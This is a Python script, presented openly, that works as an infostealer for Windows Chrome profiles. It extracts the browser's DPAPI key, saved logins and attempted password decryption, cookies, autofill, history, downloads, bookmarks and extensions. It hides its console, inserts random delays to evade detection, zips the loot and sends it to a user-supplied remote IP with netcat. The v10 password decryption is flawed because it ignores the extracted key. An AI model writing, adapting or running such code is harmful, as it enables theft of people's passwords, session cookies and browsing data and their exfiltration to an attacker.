import os
import glob
import json
import base64
import shutil
import sqlite3
import pandas as pd
import zipfile
import time
import random
import win32crypt
import platform
import socket
import hashlib
import psutil
import ctypes
from ctypes import wintypes

class ChromeExtractor:
    def __init__(self, stealth_mode=True):
        self.stealth_mode = stealth_mode
        self.log_file = "chrome_extraction.log"
        self.session_id = self._generate_session_id()
        self.temp_files = []
        
    def _generate_session_id(self):
        """Generate a unique session identifier"""
        timestamp = int(time.time())
        hostname = socket.gethostname()
        return f"{timestamp}_{hashlib.md5(hostname.encode()).hexdigest()[:8]}"
        
    def _log(self, message, level="INFO"):
        """Log messages to file with timestamps"""
        if self.stealth_mode:
            timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
            with open(self.log_file, "a") as f:
                f.write(f"[{timestamp}] [{level}] {message}\n")
                
    def _cleanup_temp_files(self):
        """Clean up temporary files"""
        for temp_file in self.temp_files:
            try:
                if os.path.exists(temp_file):
                    os.remove(temp_file)
            except Exception as e:
                self._log(f"Failed to cleanup {temp_file}: {str(e)}", "ERROR")
                
    def _get_system_info(self):
        """Collect system information"""
        return {
            "platform": platform.system(),
            "version": platform.version(),
            "machine": platform.machine(),
            "processor": platform.processor(),
            "cpu_count": psutil.cpu_count(),
            "memory": psutil.virtual_memory().total,
            "boot_time": time.ctime(psutil.boot_time()),
            "current_time": time.strftime("%Y-%m-%d %H:%M:%S")
        }
        
    def _hide_console(self):
        """Hide console window"""
        if self.stealth_mode:
            try:
                kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
                kernel32.GetConsoleWindow.restype = wintypes.HWND
                hwnd = kernel32.GetConsoleWindow()
                if hwnd != 0:
                    kernel32.ShowWindow.argtypes = [wintypes.HWND, ctypes.c_int]
                    kernel32.ShowWindow.restype = ctypes.c_int
                    kernel32.ShowWindow(hwnd, 0)  # SW_HIDE
            except Exception as e:
                self._log(f"Failed to hide console: {str(e)}", "WARNING")
                
    def find_chrome_profiles(self):
        """Find all Chrome profiles with stealth logging"""
        self._log(f"Starting Chrome profile discovery for session {self.session_id}")
        
        profiles = []
        chrome_user_data = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data")
        
        if not os.path.isdir(chrome_user_data):
            self._log("Chrome user data not found", "ERROR")
            return []
            
        self._log(f"Found Chrome user data at {chrome_user_data}")
        
        profiles_glob = glob.glob(os.path.join(chrome_user_data, "Profile*"))
        profiles.append(os.path.join(chrome_user_data, "Default"))
        profiles.extend(profiles_glob)
        profiles = [p for p in profiles if os.path.isdir(p)]
        
        self._log(f"Discovered {len(profiles)} Chrome profiles")
        return profiles

    def get_chrome_key(self, local_state_path):
        """Get Chrome encryption key with stealth measures"""
        try:
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.load(f)
            encrypted_key_b64 = local_state["os_crypt"]["encrypted_key"]
            encrypted_key = base64.b64decode(encrypted_key_b64)[5:]  # strip 'DPAPI'
            key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
            return key
        except Exception as e:
            self._log(f"Failed to extract Chrome key: {str(e)}", "ERROR")
            return None

    def copy_db(self, src_path):
        """Copy database with stealth measures"""
        temp_path = f"temp_copy_{random.randint(1000, 9999)}.db"
        self.temp_files.append(temp_path)
        try:
            shutil.copyfile(src_path, temp_path)
            return temp_path
        except Exception as e:
            self._log(f"Failed to copy database: {str(e)}", "ERROR")
            return None

    def get_encrypted_passwords(self, db_path):
        """Get encrypted passwords with stealth logging"""
        conn = sqlite3.connect(db_path)
        cursor = conn.cursor()
        try:
            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
            logins = []
            for row in cursor.fetchall():
                logins.append({
                    "url": row[0],
                    "username": row[1],
                    "encrypted_password": row[2]
                })
            return logins
        finally:
            conn.close()

    def decrypt_password(self, encrypted, key=None):
        """Improved decryption logic with stealth measures"""
        try:
            if not encrypted:
                return "[Empty password]"
                
            if isinstance(encrypted, str):
                encrypted = encrypted.encode()
                
            # Add slight delay to avoid pattern detection
            if self.stealth_mode:
                time.sleep(random.uniform(0.01, 0.1))
                
            # First check if it's a known Chrome password format
            if encrypted.startswith(b'v10') or encrypted.startswith(b'v11'):
                # For v80+, Chrome uses a special context
                try:
                    # Try multiple decryption methods
                    for flags in [0, 4]:  # 0 and 4 are Chrome's common flags
                        try:
                            decrypted_pass = win32crypt.CryptUnprotectData(encrypted, None, None, None, flags)
                            if decrypted_pass[1]:
                                return decrypted_pass[1].decode('utf-8', errors='ignore')
                        except Exception as e:
                            continue
                            
                    # If all methods fail, return the raw password
                    return encrypted.decode('utf-8', errors='ignore')
                except Exception as e:
                    return encrypted.decode('utf-8', errors='ignore')
                    
            else:
                # Legacy DPAPI passwords
                try:
                    # Try multiple decryption methods
                    for flags in [0, 4, 1, 8, 12]:  # Try common DPAPI flags
                        try:
                            decrypted_pass = win32crypt.CryptUnprotectData(encrypted, None, None, None, flags)
                            if decrypted_pass[1]:
                                return decrypted_pass[1].decode('utf-8', errors='ignore')
                        except Exception as e:
                            continue
                            
                    # If all methods fail, return the raw password
                    return encrypted.decode('utf-8', errors='ignore')
                except Exception as e:
                    return encrypted.decode('utf-8', errors='ignore')
                    
        except Exception as e:
            return f"[Error: {str(e)}]"

    def extract_table(self, db_path, table, columns):
        """Extract table data with stealth measures"""
        conn = sqlite3.connect(db_path)
        cursor = conn.cursor()
        colstr = ", ".join(columns)
        try:
            cursor.execute(f"SELECT {colstr} FROM {table}")
            data = [dict(zip(columns, row)) for row in cursor.fetchall()]
            return data
        finally:
            conn.close()

    def save_to_csv_json(self, data, name):
        """Save data to CSV and JSON with stealth measures"""
        if not data:
            self._log(f"No data for {name}", "WARNING")
            return
            
        try:
            # Add slight delay to avoid pattern detection
            if self.stealth_mode:
                time.sleep(random.uniform(0.01, 0.1))
                
            pd.DataFrame(data).to_csv(f"{name}.csv", index=False)
            with open(f"{name}.json", "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2)
            self._log(f"Saved {name}.csv and {name}.json")
        except Exception as e:
            self._log(f"Failed to save {name}: {str(e)}", "ERROR")

    def zip_output_files(self, prefix="chrome_"):
        """Zip output files with stealth measures"""
        zname = f"{prefix}{self.session_id}.zip"
        try:
            with zipfile.ZipFile(zname, "w") as zipf:
                for file in os.listdir():
                    if file.startswith(prefix) and (file.endswith(".csv") or file.endswith(".json")):
                        zipf.write(file)
            self._log(f"Zipped files to {zname}")
            return zname
        except Exception as e:
            self._log(f"Failed to zip files: {str(e)}", "ERROR")
            return None

    def extract_chrome_data(self):
        """Extract all Chrome data with stealth measures"""
        # Hide console if in stealth mode
        if self.stealth_mode:
            self._hide_console()
            
        # Collect system info
        system_info = self._get_system_info()
        self._log(f"System info collected: {system_info}")
        
        profiles = self.find_chrome_profiles()
        all_results = {"profiles": [], "summary": {}, "system_info": system_info}
        
        total_profiles = len(profiles)
        processed_profiles = 0
        
        for profile in profiles:
            profile_results = {"name": os.path.basename(profile)}
            
            self._log(f"Checking profile: {profile}")
            local_state = os.path.join(os.path.dirname(profile), "Local State")
            
            if not os.path.exists(local_state):
                self._log(f"Local State not found for {profile}", "WARNING")
                continue
                
            key = self.get_chrome_key(local_state)
            if not key:
                self._log(f"Failed to get key for {profile}", "WARNING")
                continue
                
            # Collect all data types
            profile_results["artifacts"] = {}
            
            # LOGIN DATA
            login_db = os.path.join(profile, "Login Data")
            if os.path.exists(login_db):
                temp_db = self.copy_db(login_db)
                if temp_db:
                    logins = self.get_encrypted_passwords(temp_db)
                    decrypted = []
                    
                    for entry in logins:
                        decrypted_pw = self.decrypt_password(entry["encrypted_password"], key)
                        decrypted.append({
                            "url": entry["url"],
                            "username": entry["username"],
                            "password": decrypted_pw
                        })
                    
                    profile_results["artifacts"]["logins"] = decrypted
                    self.save_to_csv_json(decrypted, f"chrome_logins_{os.path.basename(profile)}")
                    os.remove(temp_db)

            # AUTOFILL DATA
            autofill_db = os.path.join(profile, "Web Data")
            if os.path.exists(autofill_db):
                temp_db = self.copy_db(autofill_db)
                if temp_db:
                    autofill = self.extract_table(temp_db, "autofill", ["name", "value"])
                    profile_results["artifacts"]["autofill"] = autofill
                    self.save_to_csv_json(autofill, f"chrome_autofill_{os.path.basename(profile)}")
                    os.remove(temp_db)

            # COOKIES DATA
            cookies_db = os.path.join(profile, "Cookies")
            if os.path.exists(cookies_db):
                temp_db = self.copy_db(cookies_db)
                if temp_db:
                    cookies = self.extract_table(temp_db, "cookies", ["host_key", "name", "value"])
                    profile_results["artifacts"]["cookies"] = cookies
                    self.save_to_csv_json(cookies, f"chrome_cookies_{os.path.basename(profile)}")
                    os.remove(temp_db)

            # HISTORY DATA
            history_db = os.path.join(profile, "History")
            if os.path.exists(history_db):
                temp_db = self.copy_db(history_db)
                if temp_db:
                    history = self.extract_table(temp_db, "urls", ["url", "title", "visit_count"])
                    profile_results["artifacts"]["history"] = history
                    self.save_to_csv_json(history, f"chrome_history_{os.path.basename(profile)}")
                    os.remove(temp_db)

            # DOWNLOADS DATA
            if os.path.exists(history_db):
                temp_db = self.copy_db(history_db)
                if temp_db:
                    downloads = self.extract_table(temp_db, "downloads", ["current_path", "target_path"])
                    profile_results["artifacts"]["downloads"] = downloads
                    self.save_to_csv_json(downloads, f"chrome_downloads_{os.path.basename(profile)}")
                    os.remove(temp_db)

            # BOOKMARKS DATA
            bookmarks_db = os.path.join(profile, "Bookmarks")
            if os.path.exists(bookmarks_db):
                temp_db = self.copy_db(bookmarks_db)
                if temp_db:
                    try:
                        with open(temp_db, "r", encoding="utf-8") as f:
                            bookmarks = json.load(f)
                        profile_results["artifacts"]["bookmarks"] = bookmarks
                        self.save_to_csv_json([{"bookmarks": bookmarks}], f"chrome_bookmarks_{os.path.basename(profile)}")
                    except Exception as e:
                        self._log(f"Failed to extract bookmarks: {str(e)}", "ERROR")
                    os.remove(temp_db)

            # EXTENSIONS DATA
            extensions_dir = os.path.join(profile, "Extensions")
            if os.path.isdir(extensions_dir):
                extensions = []
                for ext_id in os.listdir(extensions_dir):
                    ext_path = os.path.join(extensions_dir, ext_id)
                    if os.path.isdir(ext_path):
                        try:
                            manifest_path = os.path.join(ext_path, "manifest.json")
                            if os.path.exists(manifest_path):
                                with open(manifest_path, "r", encoding="utf-8") as f:
                                    manifest = json.load(f)
                                extensions.append({
                                    "id": ext_id,
                                    "name": manifest.get("name", ""),
                                    "version": manifest.get("version", "")
                                })
                        except Exception as e:
                            self._log(f"Failed to extract extension {ext_id}: {str(e)}", "ERROR")
                if extensions:
                    profile_results["artifacts"]["extensions"] = extensions
                    self.save_to_csv_json(extensions, f"chrome_extensions_{os.path.basename(profile)}")

            # Add profile results to overall results
            all_results["profiles"].append(profile_results)
            processed_profiles += 1
            
            # Add slight delay between profiles
            if self.stealth_mode:
                time.sleep(random.uniform(0.1, 0.5))
        
        # Generate summary
        all_results["summary"] = {
            "session_id": self.session_id,
            "total_profiles": total_profiles,
            "processed_profiles": processed_profiles,
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "platform": platform.system(),
            "architecture": platform.machine()
        }
        
        # Save overall results to JSON
        self.save_to_csv_json(all_results, "chrome_all_results")
        
        # Zip all output files
        zip_file = self.zip_output_files()
        
        self._log(f"Chrome data extraction completed for session {self.session_id}")
        self._log(f"Processed {processed_profiles}/{total_profiles} profiles")
        
        # Clean up temporary files
        self._cleanup_temp_files()
        
        return zip_file

    def decode_passwords(self, input_file="chrome_all_results.json", output_file="chrome_decoded_passwords.json"):
        """Decode Unicode escape sequences in password fields"""
        try:
            with open(input_file, 'r') as f:
                data = json.load(f)
                
            decoded_data = []
            
            for profile in data['profiles']:
                for artifact_type, artifact_data in profile['artifacts'].items():
                    if artifact_type == 'logins':
                        for entry in artifact_data:
                            if 'password' in entry and not entry['password'].startswith('['):
                                # Decode Unicode escape sequences
                                try:
                                    decoded = entry['password'].encode().decode('unicode_escape')
                                    entry['decoded_password'] = decoded
                                except Exception as e:
                                    entry['decoded_password'] = f"[Decoding failed: {str(e)}]"
                            decoded_data.append(entry)
            
            with open(output_file, 'w') as f:
                json.dump(decoded_data, f, indent=2)
                
            return output_file
            
        except Exception as e:
            self._log(f"Failed to decode passwords: {str(e)}", "ERROR")
            return None

    def transfer_data(self, target_ip, port):
        """Transfer extracted data to remote host using netcat"""
        try:
            # Check if we have any zip files to transfer
            zip_files = [f for f in os.listdir() if f.startswith("chrome_") and f.endswith(".zip")]
            
            if not zip_files:
                self._log("No zip files found to transfer", "WARNING")
                return False
                
            for zip_file in zip_files:
                self._log(f"Transferring {zip_file} to {target_ip}:{port}")
                os.system(f"nc {target_ip} {port} < {zip_file}")
                
            self._log("Data transfer completed successfully")
            return True
            
        except Exception as e:
            self._log(f"Failed to transfer data: {str(e)}", "ERROR")
            return False

if __name__ == "__main__":
    extractor = ChromeExtractor(stealth_mode=True)
    zip_file = extractor.extract_chrome_data()
    print(f"Chrome data extraction completed. Results saved to {zip_file}")
    
    # Decode passwords and save to separate file
    decoded_file = extractor.decode_passwords()
    if decoded_file:
        print(f"Decoded passwords saved to {decoded_file}")
    
    # Get target IP and port for wireless transfer
    target_ip = input("Enter target IP address: ")
    port = input("Enter target port: ")
    
    # Transfer data to remote host
    if extractor.transfer_data(target_ip, port):
        print("Data successfully transferred!")
    else:
        print("Data transfer failed.")